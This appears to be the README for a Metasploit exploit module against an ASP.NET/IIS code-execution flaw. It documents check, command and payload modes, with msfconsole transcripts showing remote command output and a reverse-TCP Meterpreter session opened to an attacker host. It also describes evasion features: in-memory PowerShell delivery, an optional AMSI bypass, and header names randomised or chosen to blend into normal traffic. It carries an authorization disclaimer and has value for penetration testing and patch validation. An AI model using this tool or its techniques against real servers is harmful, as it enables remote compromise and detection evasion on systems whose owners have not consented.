# NemesIIS — CVE-2026-142748 Metasploit Module

A Metasploit exploit module for **NemesIIS** (CVE-2026-142748), the ASP.NET
Framework code-execution flaw disclosed in December 2026. The module checks
targets, runs single commands with output returned, and delivers staged
Meterpreter payloads (bind or reverse TCP) through a single HTTP request,
with nothing written to disk on the target.

Original vulnerability research: Searchlight Cyber
- Technical writeup: https://www.slcyber.io/research/nemesiis-writeup
- VulnCheck analysis: https://www.vulncheck.com/blog/cve-2026-142748-nemesiis

Use only on systems you own or are explicitly authorized to test.

## Metasploit module

`modules/exploits/windows/http/nemesiis_aspnet_winsxs.rb` is a Metasploit
exploit module with the same code-execution primitive and three modes:
`check`, `command`, and `payload`.

### What makes this module different

The public PoCs send the command inside the crafted URL, which is capped at
64 printable characters and rejects quotes, pipes, and other special
characters. This module moves the command into a **custom HTTP request
header** (the channel idea comes from
[Lulztigre's independent PoC](https://github.com/Lulztigre/nemesiis-CVE-2026-142748)),
so payloads are no longer bound by the URL limit — slashes, quotes, pipes, and
percent signs are all fine, and a full staged Meterpreter stager fits
comfortably (~5.5 KB, well under the IIS request-header limit).

- **`MODE check` (the default, required option)** — verifies the target and
  spawns no payload handlers or listeners. Sweeping a host list is fast and
  clean, and the verdict prints green when code execution is confirmed, red
  otherwise.
- **`MODE command`** — runs the `CMD` option (default `whoami`) under
  `cmd.exe /c` and returns its output. `Shell()` returns as soon as the
  process starts, so the injected VB redirects stdout/stderr to a temp file
  under `C:\Windows\Temp`; a second request reads the file back into the
  response with `System.IO.File.ReadAllText`, deletes it with `Kill`, and
  binds the response to a fresh nonce. No payload, no listener, and no
  dependence on Windows Script Host.
- **`MODE payload`** — delivers the selected Metasploit payload after silently
  re-verifying code execution through the auto-detected (or pinned) WinSxS
  component, and refuses to fire without proof.
- **Random header name per run** — the command header defaults to a fresh
  8-character value (e.g. `Az2QUi1g`) on every module instance, so repeat runs
  and sweeps don't share one indicator. Pin it with `HEADER` if you need a
  stable name (e.g. `X-Correlation-Id` blends into normal traffic).
- **Works with Windows Script Host disabled** — the injected VB launches the
  payload with `Shell()` (CreateProcess semantics) rather than
  `WScript.Shell`, which hangs on hosts where WSH is disabled, and command
  output is read back with `System.IO.File` rather than
  `WScript.Shell.Exec`.
- **Bitness-matched in-memory delivery** — the payload is a compressed,
  base64-encoded PowerShell reflection cradle with single-character template
  variable names, executed by the `powershell.exe` matching the payload
  architecture (x86 payload → `SysWOW64`, x64 → `sysnative`). Nothing touches
  disk.
- **Raw-socket HTTP client** — requests go over a hand-built HTTP/1.1 request
  (SSL-aware) so the crafted traversal path survives cookieless-session
  parsing and HTTP.sys normalization byte for byte.
- **Graceful multi-target runs** — dead hosts fail after one connect timeout
  instead of stalling on every probe, so `RHOSTS` sweeps move on.

### Installation

```sh
mkdir -p ~/.msf4/modules/exploits/windows/http
ln -s "$PWD/modules/exploits/windows/http/nemesiis_aspnet_winsxs.rb" \
      ~/.msf4/modules/exploits/windows/http/
msfconsole -q
```

If a newly added module fails to load, delete
`~/.msf4/store/module_metadata_cache.json` and restart `msfconsole`. To pick
up edits to an already-loaded module, `reload` (current module) or
`reload_all` from inside msfconsole.

### Usage

Check a target (default — no listeners, just a vulnerability verdict):

```text
msf > use exploit/windows/http/nemesiis_aspnet_winsxs
msf exploit(.../nemesiis_aspnet_winsxs) > set RHOSTS 10.0.2.21
msf exploit(.../nemesiis_aspnet_winsxs) > run

[*] Exploiting target 10.0.2.21
[+] 10.0.2.21:80 - Check-only run: the target is vulnerable (VB code execution confirmed through x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3)
[*] Exploit completed, but no session was created.
```

Run one command and get its output back (no payload, no listener):

```text
msf exploit(.../nemesiis_aspnet_winsxs) > set MODE command
msf exploit(.../nemesiis_aspnet_winsxs) > set CMD whoami
msf exploit(.../nemesiis_aspnet_winsxs) > run

[*] 10.0.2.21:80 - Executing command through x86_netfx4-aspnet_webadmin_... (command header 0xMoxrA4)
[+] 10.0.2.21:80 - Command executed; output:
iis apppool\defaultapppool
```

Cmd metacharacters behave normally because `CMD` is passed to `cmd.exe /c`
through the header:

```text
msf exploit(.../nemesiis_aspnet_winsxs) > set CMD 'ipconfig | findstr /i "IPv4 DNS"'
[+] 10.0.2.21:80 - Command executed; output:
   Connection-specific DNS Suffix  . :
   IPv4 Address. . . . . . . . . . : 10.0.2.21
```

Deliver a payload:

```text
msf exploit(.../nemesiis_aspnet_winsxs) > set MODE payload
msf exploit(.../nemesiis_aspnet_winsxs) > set PAYLOAD windows/meterpreter/reverse_tcp
msf exploit(.../nemesiis_aspnet_winsxs) > set LHOST 10.0.2.7
msf exploit(.../nemesiis_aspnet_winsxs) > run

[*] Exploiting target 10.0.2.21
[*] Started reverse TCP handler on 10.0.2.7:4444
[*] 10.0.2.21:80 - Executing VB injection through x86_netfx4-aspnet_webadmin_... (command header ijgnxHNs)
[*] Sending stage (188998 bytes) to 10.0.2.21
[+] 10.0.2.21:80 - The target accepted the payload; waiting for the session
[*] Meterpreter session 1 opened (10.0.2.7:4444 -> 10.0.2.21:51048) ...
```

For HTTPS targets:

```text
msf exploit(.../nemesiis_aspnet_winsxs) > set RPORT 443
msf exploit(.../nemesiis_aspnet_winsxs) > set SSL true
```

Certificates are not verified, matching Metasploit convention (the Python PoC
verifies unless `-k/--insecure` is given); `SSLVersion` can pin a protocol
version for old hosts. The HTTPS request path, including the crafted traversal
URL and the command header, was validated against a TLS fixture.

Sweeping multiple hosts works in all modes; unreachable hosts are skipped with
a clear per-host error:

```text
msf exploit(.../nemesiis_aspnet_winsxs) > set RHOSTS 10.0.2.21 10.0.2.20 10.0.2.19
```

### Options

| Option | Default | Required | Description |
| --- | --- | --- | --- |
| `RHOSTS` | — | yes | The target host(s) |
| `RPORT` | `80` | yes | The target port (TCP) |
| `SSL` | `false` | no | Use HTTPS (standard Tcp mixin option) |
| `TARGETURI` | `/` | yes | Base path of the target IIS application |
| `MODE` | `check` | yes | Set mode to check, command, or payload |
| `CMD` | `whoami` | no | Command to execute on target and return output (requires `MODE command`) |
| `HEADER` | `random` | no | Set a custom header or `random` for a fresh name each run |
| `WINSXS_COMPONENT` | auto | no | WinSxS component directory (e.g. `x86_netfx4-aspnet_webadmin_...`) or `component/page.aspx` path; auto-detected when unset |
| `TIMEOUT` | `20` | yes | Seconds to wait for each target HTTP response |
| `AMSIBYPASS` | `false` | no | Prepend a PowerShell AMSI bypass to the payload (advanced) |

### Payload guidance

The default payload is `windows/meterpreter/bind_tcp` because it needs no
user-supplied payload options — check and command mode then work with zero
payload configuration. For a reverse connection:
`set PAYLOAD windows/meterpreter/reverse_tcp` and `set LHOST`. Prefer **staged**
payloads (`windows/meterpreter/bind_tcp`, `windows/meterpreter/reverse_tcp`):
a staged stager is only a few hundred bytes and fits the command header, while
a stageless payload exceeds the IIS request-header limit. Bind needs no
outbound connectivity from the target; reverse needs egress to `LHOST:LPORT`.

Command-mode notes: the temp file holding the output is written under
`C:\Windows\Temp`, which must be writable by the app pool identity (it is on
default builds); the read-back response is capped at 64 KiB, and the module
retries the read for a few seconds because `Shell()` does not wait for the
command to finish.

### How it works (short version)

A crafted URL combines legacy path traversal with cookieless-session URL
parsing to reach an ASPX page inside `C:\Windows\WinSxS`. Unicode quotes and a
line separator place VB.NET statements into the source ASP.NET generates for
that page, and ASP.NET compiles and runs them in the IIS worker process. The
injected VB reads the attacker's command from the custom request header and
runs it via `Shell(..., AppWinStyle.Hide)`. WinSxS components verified on clean
Server 2016/2022/2025 images are probed automatically; the first one that
returns a nonce proof in the response is used. A raw `&` never appears
unencoded in the URL segment because it breaks the cookieless query smuggling
(the module percent-encodes it where the injected source needs concatenation).

### Hardened-target notes

Two controls defeat the payload silently: **Windows Script Host disabled**
(handled — the module uses `Shell()`, not `WScript.Shell`) and **real-time
antivirus behavior monitoring**, which kills the in-memory shellcode cradle
even when AMSI script scanning is bypassed. On lab targets, disable real-time
protection or the module reports success but no session arrives. Repeated
exploit attempts can also leave orphaned processes that exhaust session-0
resources — space out retries, or run `taskkill /F /IM powershell.exe`
through `MODE command` to clean up.

A missing proof does not mean a host is patched: front ends, site
configuration, and compilation failures can all block the marker.

### Lab validation

On Windows Server 2025 (build 26100, hostname LAB-CA1) with Windows Script
Host disabled: `MODE check` reports vulnerable through
`x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3`,
`MODE command` returned `iis apppool\defaultapppool` for `whoami` and filtered
`ipconfig` output for a piped `findstr` command, and both
`windows/meterpreter/bind_tcp` and `windows/meterpreter/reverse_tcp` returned
interactive sessions as the app pool identity.

### Credits

- Vulnerability research: [Searchlight Cyber](https://www.slcyber.io/research/nemesiis)
- Module author: renmizo
- Header-channel idea: [Lulztigre](https://github.com/Lulztigre/nemesiis-CVE-2026-142748) (independent PoC)
- WinSxS name corpus / detection patterns: [dinosn](https://github.com/dinosn/CVE-2026-142748) (detection PoC)

## References

- [Microsoft CVE record](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748)
- [Searchlight Cyber analysis](https://www.slcyber.io/research/nemesiis)
- [Searchlight Cyber technical writeup](https://www.slcyber.io/research/nemesiis-writeup)
- [VulnCheck analysis](https://www.vulncheck.com/blog/cve-2026-142748-nemesiis)
- [Lulztigre independent PoC](https://github.com/Lulztigre/nemesiis-CVE-2026-142748)
- [dinosn detection PoC](https://github.com/dinosn/CVE-2026-142748)
- [ProjectDiscovery Nuclei template](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2026/CVE-2026-142748.yaml)

## Disclaimer

This software is provided for authorized security testing and educational
purposes only. Unauthorized access to computer systems is illegal. The author
accepts no liability for misuse.
